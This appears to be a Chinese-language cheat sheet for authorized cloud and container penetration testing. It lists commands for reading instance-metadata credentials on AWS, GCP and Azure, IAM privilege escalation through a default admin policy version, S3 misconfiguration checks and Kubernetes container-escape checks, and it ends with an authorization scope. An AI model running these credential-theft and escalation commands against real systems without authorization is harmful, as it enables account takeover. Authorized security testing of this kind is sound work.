# 云与容器

## 入口

先判身份与权限面，再谈利用。

```bash
aws sts get-caller-identity
aws iam list-attached-user-policies --user-name ROLE_A
aws iam list-user-policies --user-name ROLE_A
```

容器一侧：

```bash
kubectl auth can-i --list
kubectl get pods -A -o wide
```

## 命令

元数据端点（先拿凭据再谈横向）：

```bash
# AWS：IMDSv2 两步
TOKEN=$(curl -sX PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 60")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
# GCP
curl -s -H "Metadata-Flavor: Google" http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
# Azure
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
```

IAM 提权路径（按可用权限选）：

```bash
aws iam list-roles --query 'Roles[?AssumeRolePolicyDocument]' --output json
aws lambda list-functions --query 'Functions[].FunctionName'
aws iam create-policy-version --policy-arn ARN --policy-document file://admin.json --set-as-default
```

S3 枚举与误配置：

```bash
aws s3 ls
aws s3api get-bucket-acl --bucket NAME
aws s3api get-bucket-policy --bucket NAME
```

容器逃逸（逐条验证，不做组合猜测）：

```bash
kubectl auth can-i create pods --as system:anonymous
kubectl exec -it POD -- sh -c 'ls -l /var/run/docker.sock'
kubectl get pod POD -o yaml | grep -E 'privileged|hostPath|hostPID'
```

## 判据

| 现象 | 含义 |
|---|---|
| `get-caller-identity` 返回 ARN | 凭据有效，进入权限枚举 |
| 元数据返回 Role 名 | 可尝试 AssumeRole 链 |
| `can-i --list` 含 `create pods` 或 `exec` | 集群内横向可行 |
| 挂载 `docker.sock` 或 `privileged` | 宿主机可达 |

权限一条条证：`--dry-run=client` 先验，别直接打生产。

## 产出

一份最小路径图：起始身份 → 中间凭据 → 目标资源，三个节点加两条边。

```text
user/ci → (iam:PassRole) → role/deployer → (lambda:UpdateFunctionCode) → 代码执行
```

## 失败模式

| 现象 | 原因 | 处理 |
|---|---|---|
| 元数据 401 | IMDSv2 未取 token | 先 PUT 拿 token |
| `AccessDenied` 但策略看似允许 | 有 SCP 或权限边界 | 查 `list-policies` 与 SCP |
| S3 403 但桶存在 | 需要签名 | 用有效凭据重试 |
| 集群 exec 拒绝 | RBAC 收紧 | 改查 `secrets` 读取权限 |

## 边界

只在本账号或书面授权范围内操作；修改 IAM、删除资源、创建后门一律不做。缺授权标「未验证」。
